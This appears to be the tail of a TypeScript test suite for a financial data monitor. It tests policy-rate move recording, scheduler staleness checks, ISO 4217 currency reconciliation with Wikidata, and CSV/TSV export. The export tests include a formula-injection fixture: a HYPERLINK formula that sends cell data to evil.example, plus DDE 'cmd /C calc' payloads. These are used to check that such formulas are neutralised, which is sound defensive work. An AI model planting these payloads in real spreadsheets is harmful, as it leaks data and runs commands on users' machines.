ok(officialAsked.some((u) => /cosd=\d{4}-01-01/.test(u)) && officialAsked.every((u) => !/cosd=20(2[0-4])/.test(u)), 'the window starts on 1 January of last year, worked out at each read');
// A long absence: fifteen moves of the Fed's range since the last reading (built here, one a month): the 12
// newest one by one, the 3 oldest in one change, none dropped unsaid.
{
  const fedSteps = Array.from({ length: 16 }, (_, i) => new Date(Date.UTC(2025, 6 + i, 1)).toISOString().slice(0, 10));
  const rows = (upper: boolean) => { const out: string[] = []; for (let t = Date.parse('2025-06-01T00:00:00Z'); t <= Date.parse('2026-12-20T00:00:00Z'); t += DAYMS) { const d = new Date(t).toISOString().slice(0, 10); const k = fedSteps.filter((x) => x <= d).length; const mid = k % 2 ? 4.125 : 3.875; out.push(`${d},${(upper ? mid + 0.125 : mid - 0.125).toFixed(3)}`); } return out; };
  fedU = 'observation_date,DFEDTARU\n' + rows(true).join('\n') + '\n'; fedL = 'observation_date,DFEDTARL\n' + rows(false).join('\n') + '\n';
  CH.kvSet(M.OFFICIAL_SEEN_KV ?? MW.OFFICIAL_SEEN_KV, { ...CH.kvGet(MW.OFFICIAL_SEEN_KV, {}), US: '2025-07-15' });
  await freshOfficial();
  const nRate = CH.recentChanges({ kinds: ['rate'], limit: 500 }).length;
  const r5 = await MW.checkOfficialRates({ now: Date.parse('2026-12-21T12:00:00Z'), maxAgeSec: 3300, lastSuccessAt: Date.parse('2025-07-15T12:00:00Z') });
  const fresh5 = CH.recentChanges({ kinds: ['rate'], limit: 500 }).slice(0, CH.recentChanges({ kinds: ['rate'], limit: 500 }).length - nRate);
  const one = fresh5.filter((c: any) => c.key.startsWith('rate:USA:')), more = fresh5.filter((c: any) => c.key.startsWith('rate:official-more:'));
  const newest12 = fedSteps.slice(1).slice(-12);
  ok(r5.found === 15 && r5.recorded === 13 && one.length === 12 && newest12.every((d) => one.some((c: any) => c.key.startsWith(`rate:USA:${d}:`))) && more.length === 1 && /^3 more policy-rate moves, from 1 Aug 2025 to 1 Oct 2025, from the banks’ own series$/.test(more[0].title) && more[0].importance === 5 && /Federal Reserve/.test(more[0].detail),
    'fifteen moves found at once: the 12 newest one by one, the 3 oldest in one change naming them', { found: r5.found, recorded: r5.recorded, one: one.length, more: more.map((c: any) => c.title) });
  fedU = fxm('fred-dfedtaru.csv'); fedL = fxm('fred-dfedtarl.csv'); await freshOfficial();
}

// A year away: the banks' own series hold 15 moves of the Fed's range, the BIS's daily series 30 (the same 15
// and 15 of three banks the policy-rates job does not read). Each job records its newest moves one by one (the
// central-bank job 20, policy-rates 12) and the rest in one summary. Whichever job runs first, every move is
// told exactly once: on its own (in the feed), or in exactly one summary (kv rate:summarised). Two layouts: 3 of
// the other banks' moves before the Fed's and 12 after (the BIS's summary then holds Fed moves among the 12
// newest of the Fed's own series), or all 15 before (policy-rates' summary then holds Fed moves among the BIS's
// 20 newest). A clock pinned to 21 Dec 2026; each run has days, so keys, of its own.
console.log('A year away: each policy-rate move told once, on its own or in one summary, whichever job runs first');
{
  const RealDate = Date; let offset = 0;
  class PinnedDate extends RealDate {
    constructor(...a: any[]) { if (a.length) super(...(a as [any])); else super(RealDate.now() + offset); }
    static now() { return RealDate.now() + offset; }
  }
  const NOWY = RealDate.parse('2026-12-21T12:00:00Z'), SEEN = '2025-12-21';
  const dayAfter = (from: string, n: number) => new RealDate(RealDate.parse(`${from}T00:00:00Z`) + n * DAYMS).toISOString().slice(0, 10);
  const OTHERS: [string, string, number][] = [['CH', 'CHE', 0.5], ['JP', 'JPN', 0.75], ['SE', 'SWE', 2]];
  const captured: any[] = []; let capturing = false;
  CH.onChange((c: any) => { if (capturing) captured.push(c); });
  const kept = { official: CH.kvGet(MW.OFFICIAL_SEEN_KV, {}), cbank: CH.kvGet('cbank:rates', null), told: CH.kvGet(M.RATE_SUMMARISED_KV, {}) };
  // Kept 400 days: an entry 401 days old goes with the next summary, one 399 days old stays.
  CH.kvSet(M.RATE_SUMMARISED_KV, { ...kept.told, 'rate:TEST:old': new RealDate(NOWY - 401 * DAYMS).toISOString(), 'rate:TEST:kept': new RealDate(NOWY - 399 * DAYMS).toISOString() });
  (globalThis as any).Date = PinnedDate; offset = NOWY - RealDate.now(); NET.resetHosts();
  try {
    const yearAway = async (shift: number, nBefore: number, bisFirst: boolean) => {
      const start = dayAfter(SEEN, 7 + shift);
      const fedDays = Array.from({ length: 15 }, (_, i) => dayAfter(start, 105 + 10 * i));
      const otherDays = Array.from({ length: 15 }, (_, j) => dayAfter(start, j < nBefore ? 7 * j : 252 + 7 * (j - nBefore)));
      // The Fed's mid-point after its move i, 3.375 before the first: not the values of the moves above, so no key is shared with them.
      const fedMid = (i: number) => (i % 2 ? 3.375 : 3.625);
      const midOn = (d: string) => { const k = fedDays.filter((x) => x <= d).length; return k ? fedMid(k - 1) : 3.375; };
      const otherVal = (j: number) => OTHERS[j % 3][2] + (Math.floor(j / 3) % 2 ? 0 : 0.25);
      const fedKeys = fedDays.map((d, i) => `rate:USA:${d}:${fedMid(i)}`);
      const keys = [...fedKeys, ...otherDays.map((d, j) => `rate:${OTHERS[j % 3][1]}:${d}:${otherVal(j)}`)];
      const fred = (u: boolean) => { const out: string[] = []; for (let t = RealDate.parse('2025-01-01T00:00:00Z'); t <= RealDate.parse('2026-12-20T00:00:00Z'); t += DAYMS) { const d = new RealDate(t).toISOString().slice(0, 10); out.push(`${d},${(midOn(d) + (u ? 0.125 : -0.125)).toFixed(3)}`); } return out.join('\n'); };
      fedU = `observation_date,DFEDTARU\n${fred(true)}\n`; fedL = `observation_date,DFEDTARL\n${fred(false)}\n`;
      const bis = M.parseBisDaily(['REF_AREA,TIME_PERIOD,OBS_VALUE', `US,${dayAfter(SEEN, -5)},3.375`, ...fedDays.map((d, i) => `US,${d},${fedMid(i)}`), `US,2026-12-18,${fedMid(14)}`,
        ...OTHERS.map(([a, , v]) => `${a},${dayAfter(SEEN, -5)},${v}`), ...otherDays.map((d, j) => `${OTHERS[j % 3][0]},${d},${otherVal(j)}`), ...OTHERS.map(([a], n) => `${a},2026-12-18,${otherVal(12 + n)}`)].join('\n') + '\n');
      CH.kvSet(MW.OFFICIAL_SEEN_KV, { ...CH.kvGet(MW.OFFICIAL_SEEN_KV, {}), US: SEEN });
      CH.kvSet('cbank:rates', { at: `${SEEN}T12:00:00.000Z`, days: { US: SEEN, CH: SEEN, JP: SEEN, SE: SEEN }, first: {}, steps: {} });
      await freshOfficial(); captured.length = 0; capturing = true;
      const viaBis = () => CB.recordRateMoves(bis, {}, NOWY);
      const viaOwn = () => MW.checkOfficialRates({ now: NOWY, maxAgeSec: 3300, lastSuccessAt: RealDate.parse(`${SEEN}T12:00:00Z`) });
      let b: any, o: any;
      if (bisFirst) { b = viaBis(); o = await viaOwn(); } else { o = await viaOwn(); b = viaBis(); }
      capturing = false;
      const told = CH.kvGet(M.RATE_SUMMARISED_KV, {});
      const summaries = captured.filter((c) => /^rate:(official-)?more:/.test(c.key));
      return {
        b, o, fedKeys, told, summaries, alone: keys.filter((k) => CH.getChange(k)).length,
        inSummaries: summaries.reduce((n, c) => n + Number(/^(\d+) more policy-rate move/.exec(c.title)?.[1] ?? NaN), 0),
        once: keys.every((k) => (CH.getChange(k) ? 1 : 0) + (k in told ? 1 : 0) === 1),
        stray: captured.filter((c) => !keys.includes(c.key) && !summaries.includes(c)).map((c) => c.key),
      };
    };
    const show = (r: any) => ({ bis: { found: r.b.found, recorded: r.b.recorded, summarised: r.b.summarised }, own: { found: r.o.found, recorded: r.o.recorded }, alone: r.alone, inSummaries: r.inSummaries, once: r.once, stray: r.stray, summaries: r.summaries.map((c: any) => c.title) });
    const a = await yearAway(0, 3, true);
    ok(a.b.found === 30 && a.b.recorded === 21 && a.b.summarised === 10 && a.o.found === 15 && a.o.recorded === 0 && a.alone === 20 && a.inSummaries === 10 && a.once && !a.stray.length,
      'a year away, the BIS first: the central-bank job records 20 moves on their own and 10 in one summary; policy-rates then records nothing; every move told once', show(a));
    ok(!CH.getChange(a.fedKeys[6]) && !!a.told[a.fedKeys[6]] && !CH.getChange(a.fedKeys[3]),
      '(F4) a Fed move inside the BIS’s summary, among the 12 newest of the Fed’s own series, is skipped by policy-rates: not recorded again on its own', { key: a.fedKeys[6], inFeed: !!CH.getChange(a.fedKeys[6]) });
    ok(!('rate:TEST:old' in a.told) && 'rate:TEST:kept' in a.told, 'rate:summarised keeps a move 400 days: one summarised 401 days ago is dropped at the next summary, one 399 days ago kept');
    const b = await yearAway(1, 3, false);
    const bisMore = b.summaries.find((c: any) => c.key.startsWith('rate:more:'));
    ok(b.o.recorded === 13 && b.b.recorded === 13 && b.b.summarised === 3 && b.alone === 24 && b.inSummaries === 6 && b.once && !b.stray.length && /7 more found with them had already been announced, so they are not repeated\./.test(bisMore?.detail || ''),
      'policy-rates first: it records 12 on their own and 3 in one summary; the central-bank job’s summary then holds only the 3 moves told nowhere yet and says 7 more were announced already; every move told once', { ...show(b), detail: bisMore?.detail });
    const c = await yearAway(2, 15, true);
    ok(c.b.recorded === 21 && c.b.summarised === 10 && c.o.recorded === 0 && c.alone === 20 && c.inSummaries === 10 && c.once && !c.stray.length,
      'the other banks’ moves all before the Fed’s, the BIS first: the Fed’s 3 oldest are already in the feed, so policy-rates records no summary; every move told once', show(c));
    const d = await yearAway(3, 15, false);
    ok(d.o.recorded === 13 && d.b.recorded === 6 && d.b.summarised === 10 && d.alone === 17 && d.inSummaries === 13 && d.once && !d.stray.length && !CH.getChange(d.fedKeys[0]) && !!d.told[d.fedKeys[0]],
      'and policy-rates first: the Fed moves inside its summary, among the BIS’s 20 newest, are skipped by the central-bank job; every move told once', show(d));
  } finally {
    capturing = false; (globalThis as any).Date = RealDate; NET.resetHosts();
    CH.kvSet(MW.OFFICIAL_SEEN_KV, kept.official); CH.kvSet('cbank:rates', kept.cbank); CH.kvSet(M.RATE_SUMMARISED_KV, kept.told);
    fedU = fxm('fred-dfedtaru.csv'); fedL = fxm('fred-dfedtarl.csv'); await freshOfficial();
  }
}

// Holiday weeks: the Bank of Canada's series and the Bank of England's and Bank of Canada's curves run two
// business days behind, so on 30 Dec 2026 their newest day is 23 Dec. Through the scheduler's own rule, the
// two jobs' limits leave no false "frozen" each Christmas.
{
  SC._test.reset(); SC._test.setSpacing(0); SC._test.pin(Date.parse('2026-12-30T18:00:00Z'));
  for (const [id, days, newest] of [['probe-markets', MW.NEWEST_DAYS.markets, '2026-12-23'], ['probe-rates', MW.NEWEST_DAYS.policyRates, '2026-12-23'], ['probe-stopped', Math.max(MW.NEWEST_DAYS.markets, MW.NEWEST_DAYS.policyRates), '2026-12-19']] as const)
    SC.registerJob({ id, label: id, group: 'markets', everyMs: 3600_000, firstDelayMs: 0, sourceIds: [], expectNewestDays: days, run: async () => ({ newest, fresh: true }) });
  SC._test.only(['probe-markets', 'probe-rates', 'probe-stopped']); SC.startScheduler();
  await SC._test.tick(Date.parse('2026-12-30T18:00:30Z')); await SC._test.idle();
  const probes = ['probe-markets', 'probe-rates'].map((id) => SC.jobStatus(id));
  ok(probes.every((j: any) => j?.runs === 1 && j.state !== 'frozen' && !j.frozenSince), 'on 30 Dec the newest day of the markets’ and the policy-rate sources is 23 Dec (two business days behind, over Christmas): not called frozen', probes.map((j: any) => ({ id: j?.id, state: j?.state, limit: j?.expectNewestDays })));
  const stopped = SC.jobStatus('probe-stopped');
  ok(stopped?.state === 'frozen' && !!stopped.frozenSince, 'while a source whose newest day is 19 Dec on 30 Dec (eleven days) is called frozen with the same limit', { state: stopped?.state, limit: stopped?.expectNewestDays });
  SC._test.reset(); SC._test.unpin();
}

// ───────────────────────── Currencies in use (connector 'currencies') ─────────────────────────
console.log('Currencies: ISO 4217 confirmed by Wikidata');
const CUR = await imp('server/web/currencies.ts');
const CO = await imp('server/consistency.ts');
let isoXml = fxm('iso4217-list-one.xml');
globalThis.fetch = (async (u: any, init?: any) => {
  const url = String(u?.url || u);
  if (url === CUR.ISO_4217_URL) return new Response(isoXml, { status: 200, headers: { 'content-type': 'application/xml', 'last-modified': 'Tue, 01 Dec 2026 05:00:51 GMT' } });
  return sparkFetch(u, init);
}) as any;
const isoList = CUR.parseIsoList(isoXml);
ok(isoList.published === '2026-09-17' && isoList.entries.length > 250 && isoList.entries.some((e: any) => e.country === 'BULGARIA' && e.code === 'EUR') && isoList.entries.some((e: any) => e.code === 'CHE' && e.fund), 'the ISO 4217 list: its publication date, every entry, funds marked', { published: isoList.published, n: isoList.entries.length });
ok(CUR.matchCountry('CURAÇAO') === 'CUW' && CUR.matchCountry('SINT MAARTEN (DUTCH PART)') === 'SXM' && CUR.matchCountry('KOREA (THE REPUBLIC OF)') === 'KOR' && CUR.matchCountry('BOLIVIA (PLURINATIONAL STATE OF)') === 'BOL' && CUR.matchCountry('TANZANIA, UNITED REPUBLIC OF') === 'TZA' && CUR.matchCountry('FALKLAND ISLANDS (THE) [MALVINAS]') === 'FLK' && !CUR.matchCountry('EUROPEAN UNION'),
  'ISO’s country names are matched to countries (accents, “(THE)”, “(… OF)”, “X, Y OF”, brackets); a union is not a country');
ok(CUR.matchCountry('HOLY SEE (THE)') === 'VAT' && CUR.matchCountry('KOREA (THE REPUBLIC OF)') === 'KOR' && CUR.matchCountry('KOREA (THE DEMOCRATIC PEOPLE’S REPUBLIC OF)') === 'PRK', 'ISO’s “HOLY SEE (THE)” is the Vatican (the part of “Holy See (Vatican City State)” before its bracket), while a part two countries share (Korea) decides nothing', CUR.matchCountry('HOLY SEE (THE)'));
const rec0 = CUR.reconcile(isoList, new Date().toISOString(), () => ['XXX']);
const isoOf = (iso3: string) => rec0.decisions.find((d: any) => d.iso3 === iso3)?.iso.join(',');
ok(isoOf('KOR') === 'KRW' && isoOf('PRK') === 'KPW' && isoOf('COD') === 'CDF' && isoOf('COG') === 'XAF' && isoOf('USA') === 'USD', 'the two Koreas and the two Congos each get their own currency: a bare “KOREA” is never taken for the South when the North is named in full; funds (USN) are left out', ['KOR', 'PRK', 'COD', 'COG', 'USA'].map((i) => `${i} ${isoOf(i)}`));
// Wikidata's current codes, as the wikidata-countries connector leaves them: the ISO codes, except where
// Wikidata really differs (Zimbabwe's eleven, El Salvador without the colón) and one made-up disagreement (Kiribati).
const wd: Record<string, string[]> = {};
for (const e of isoList.entries) { if (e.fund) continue; const iso3 = CUR.matchCountry(e.country); if (iso3) (wd[iso3] ||= []).push(e.code); }
Object.assign(wd, { ZWE: ['ZAR', 'GBP', 'ZWD', 'ZWN', 'ZWR', 'ZWL', 'AUD', 'USD', 'EUR', 'ZWG', 'INR', 'JPY', 'CNY'], SLV: ['USD'], KIR: ['KID'], BTN: ['BTN'] });
const setWd = () => { for (const [iso3, codes] of Object.entries(wd)) { const e = G.getEntity(`country:${iso3}`); if (e) G.upsertEntity({ id: e.id, type: e.type, name: e.name, depth: e.depth, attrs: { currencyCodesWd: codes } }); } };
CH.kvSet('seen:currencies', null); setWd();
const c1 = await CUR.refreshCurrencies({ maxAgeSec: 600 });
const cur = (iso3: string) => (G.getEntity(`country:${iso3}`)?.attrs?.currencies || []).map((c: any) => c.code).join(',');
const fact = (iso3: string) => G.getEntity(`country:${iso3}`)?.facts?.find((f: any) => f.label === 'Currency');
ok(cur('BGR') === 'EUR' && fact('BGR')?.sourceId === 'iso-4217' && !!fact('BGR')?.retrievedAt && fact('BGR')?.asOf === '2026-09-17' && /Bulgarian lev \(BGN\)/.test(fact('BGR')?.note || ''),
  'Bulgaria: the euro, from ISO 4217 confirmed by Wikidata, with the list’s date, the retrieval time and what the dataset said', { cur: cur('BGR'), fact: fact('BGR') });
ok(cur('CUW') === 'XCG' && cur('SXM') === 'XCG' && cur('SLE') === 'SLE' && cur('ZWE') === 'ZWG' && fact('ZWE')?.sourceId === 'iso-4217', 'Curaçao and Sint Maarten: the Caribbean guilder; Sierra Leone: the new leone; Zimbabwe: ZiG (Wikidata also keeps old codes: ISO’s one is among them)', ['CUW', 'SXM', 'SLE', 'ZWE'].map((i) => `${i} ${cur(i)}`));
const usersNow = M.currencyUsers();
ok(usersNow.get('EUR')?.countries.some((c: any) => c.iso3 === 'BGR') && !usersNow.has('BGN') && !usersNow.has('ANG') && usersNow.has('XCG') && usersNow.has('SLE') && !usersNow.has('SLL'), 'the currency board and the market watch follow: Bulgaria is a euro user; BGN, ANG and SLL are no longer listed');
ok(cur('KIR') === 'AUD,KID' && fact('KIR')?.sourceId !== 'iso-4217', 'Kiribati, where the two sources disagree (ISO AUD, Wikidata KID): nothing changes', cur('KIR'));
const iss = CO.audit(true);
ok(iss.some((i: any) => i.entityId === 'country:KIR' && i.category === 'fact-conflict' && i.severity === 'warning' && /ISO 4217 gives AUD; Wikidata gives KID/.test(i.message)) && iss.some((i: any) => i.entityId === 'country:SLV' && i.severity === 'info'),
  'the audit says where they disagree: a warning when the dataset matches neither (Kiribati), information when it matches one (El Salvador)', iss.filter((i: any) => ['country:KIR', 'country:SLV'].includes(i.entityId)));
ok(c1.baseline && !CH.recentChanges({ kinds: ['data'], limit: 500 }).some((c: any) => c.key.startsWith('currency:')) && c1.applied.includes('BGR') && !c1.waiting, 'the first complete reading is the starting point: currencies corrected, nothing announced', { applied: c1.applied, baseline: c1.baseline });
// The audit's words stay the same while a disagreement lasts (audit-to-feed keys a finding by its words):
// Wikidata's codes in another order, or the same list republished under a later date, change nothing.
{
  const kirMsg = () => CO.audit(true).find((i: any) => i.entityId === 'country:KIR' && i.category === 'fact-conflict')?.message;
  wd.KIR = ['KID', 'NZD']; setWd(); await CUR.refreshCurrencies({ maxAgeSec: 600 });
  const kir1 = kirMsg();
  wd.KIR = ['NZD', 'KID']; setWd(); isoXml = fxm('iso4217-list-one.xml').replace('Pblshd="2026-09-17"', 'Pblshd="2026-10-01"'); await clearKey('iso4217:list-one');
  await CUR.refreshCurrencies({ maxAgeSec: 600 });
  ok(!!kir1 && kir1 === kirMsg(), 'a disagreement keeps the same audit words when Wikidata gives its codes in another order or ISO republishes the list', [kir1, kirMsg()]);
  wd.KIR = ['KID']; setWd(); isoXml = fxm('iso4217-list-one.xml'); await clearKey('iso4217:list-one'); await CUR.refreshCurrencies({ maxAgeSec: 600 });
}
ok(!M.EURO_AREA.includes('ROU') && c1.euro?.derived.length === M.EURO_AREA.length && !c1.euro?.added.length, 'the euro area derived from ISO 4217 and the EU’s members matches the terminal’s list (Bulgaria included)', c1.euro);
// A later edition: Romania adopts the euro, and Wikidata agrees.
isoXml = fxm('iso4217-list-one.xml').replace('Pblshd="2026-09-17"', 'Pblshd="2027-01-15"').replace(/<CtryNm>ROMANIA<\/CtryNm>\s*<CcyNm>Romanian Leu<\/CcyNm>\s*<Ccy>RON<\/Ccy>\s*<CcyNbr>946<\/CcyNbr>/, '<CtryNm>ROMANIA</CtryNm>\n\t\t\t<CcyNm>Euro</CcyNm>\n\t\t\t<Ccy>EUR</Ccy>\n\t\t\t<CcyNbr>978</CcyNbr>');
wd.ROU = ['EUR']; setWd(); await clearKey('iso4217:list-one');
const c2 = await CUR.refreshCurrencies({ maxAgeSec: 600 });
const rou = CH.getChange('currency:ROU:EUR');
ok(cur('ROU') === 'EUR' && rou?.kind === 'data' && rou.sourceId === 'iso-4217' && rou.importance === 5 && rou.entityIds.includes('country:ROU') && c2.recorded === 1, 'a new edition where a country changes currency: one change, the country as its entity', { cur: cur('ROU'), rou, recorded: c2.recorded });
ok(M.EURO_AREA.includes('ROU') && CO.audit(true).some((i: any) => i.entityId === 'country:ROU' && /Euro area: ISO 4217 and Wikidata give this EU member the euro/.test(i.message)), 'the euro area follows (Romania added) and the audit says so');
// Wikidata no longer agrees for Bulgaria: back to the dataset's code until the two agree again.
wd.BGR = ['BGN']; setWd(); await clearKey('iso4217:list-one');
await CUR.refreshCurrencies({ maxAgeSec: 600 });
ok(cur('BGR') === 'BGN' && fact('BGR')?.sourceId === 'world-countries' && CO.audit(true).some((i: any) => i.entityId === 'country:BGR' && i.severity === 'info'), 'when the two sources stop agreeing, the country goes back to the dataset’s code, and the audit says why', { cur: cur('BGR'), fact: fact('BGR') });
wd.BGR = ['EUR']; setWd(); await clearKey('iso4217:list-one'); await CUR.refreshCurrencies({ maxAgeSec: 600 });
ok(cur('BGR') === 'EUR', 'and agrees again: the euro');
// Wikidata gives no codes for Bulgaria this time (no answer for it, not other codes): the euro stays, and the audit is silent about it.
wd.BGR = []; setWd(); await clearKey('iso4217:list-one'); await CUR.refreshCurrencies({ maxAgeSec: 600 });
ok(cur('BGR') === 'EUR' && fact('BGR')?.sourceId === 'iso-4217' && !CO.audit(true).some((i: any) => i.entityId === 'country:BGR' && i.category === 'fact-conflict'), 'Wikidata silent on a country (no codes, rather than other codes): the last agreed currency stays, with no audit line', { cur: cur('BGR'), fact: fact('BGR')?.sourceId });
wd.BGR = ['EUR']; setWd(); await clearKey('iso4217:list-one'); await CUR.refreshCurrencies({ maxAgeSec: 600 });
// Wikidata not loaded yet: nothing changes, the run says it waits.
const saved = G.listByType('country').filter((e: any) => e.attrs?.currencyCodesWd);
for (const e of saved) G.upsertEntity({ id: e.id, type: e.type, name: e.name, depth: e.depth, attrs: { currencyCodesWd: undefined } });
const c3 = await CUR.refreshCurrencies({ maxAgeSec: 600 });
ok(c3.waiting && c3.stale && cur('BGR') === 'EUR', 'before Wikidata’s currencies are loaded the run waits (not fresh: tried again soon), and the last agreed codes stay', c3);
setWd();
globalThis.fetch = sparkFetch;

// ───────────────────────── Export ─────────────────────────
console.log('Export of tables');
const X = await imp('src/tableExport.ts');
const rows = [['Market', 'Price', 'Note'], ['Brent', '82.10', 'front month, "ICE"'], ['Gold', '2,410.5', 'line\nbreak'], [' Copper ', '4.1', 'tab\there']];
const csv = X.toCsv(rows, { page: 'http://localhost:5180/markets?tab=commodities', at: '2026-11-20T10:00:00.000Z' });
const lines = csv.split('\r\n');
ok(lines[0] === 'Market,Price,Note' && lines[1] === 'Brent,82.10,"front month, ""ICE"""' && lines[2] === 'Gold,"2,410.5",line break' && lines[3] === 'Copper,4.1,tab here', 'CSV: commas and quotes escaped, line breaks and spaces folded', lines.slice(0, 4));
ok(lines[4] === '' && lines[5] === 'Page,http://localhost:5180/markets?tab=commodities' && lines[6] === 'Exported,2026-11-20T10:00:00.000Z' && csv.endsWith('\r\n'), 'and it says where and when it was taken', lines.slice(4));
const tsv = X.toTsv(rows).split('\n');
ok(tsv.length === 4 && tsv[1] === 'Brent\t82.10\tfront month, "ICE"' && tsv[3] === 'Copper\t4.1\ttab here', 'tab-separated for pasting: one cell per column, no stray tabs', tsv);
// Cells come from outside sources: none may run as a formula when the file is opened.
const evil = '=HYPERLINK("http://evil.example/?"&A1,"Click")';
const guarded = X.toTsv([[evil, '@SUM(A1)', '+cmd|\' /C calc\'!A0', '-2+3+cmd|\' /C calc\'!A0', '\t=1+1']]).split('\t');
ok(guarded.every((c: string) => c.startsWith("'")) && guarded[0] === `'${evil}`, 'text that a spreadsheet would run as a formula is marked as text', guarded);
const nums = X.toTsv([['-0.08%', '+1.2%', '\u22123.4%', '-$1,234', '6,910.39', '2026-11-20', '—']]).split('\t');
ok(nums.join(' ') === '-0.08% +1.2% -3.4% -$1,234 6,910.39 2026-11-20 —', 'while plain numbers stay numbers, and the typographic minus becomes the plain one', nums);
ok(X.toCsv([['=1+2', '-0.5']]).split('\r\n')[0] === "'=1+2,-0.5", 'the same in CSV', X.toCsv([['=1+2', '-0.5']]));
ok(X.fileName('Major currencies', new Date('2026-11-20T10:00:00Z')) === 'major-currencies-2026-11-20.csv' && X.fileName('Énergie & métaux', new Date('2026-11-20T10:00:00Z')) === 'energie-metaux-2026-11-20.csv' && X.fileName('', new Date('2026-11-20T10:00:00Z')) === 'table-2026-11-20.csv', 'file names from the table’s heading and the date');

console.log(failures ? `\n${failures} check(s) failed` : '\nAll monitor checks passed');
process.exit(failures ? 1 : 0);
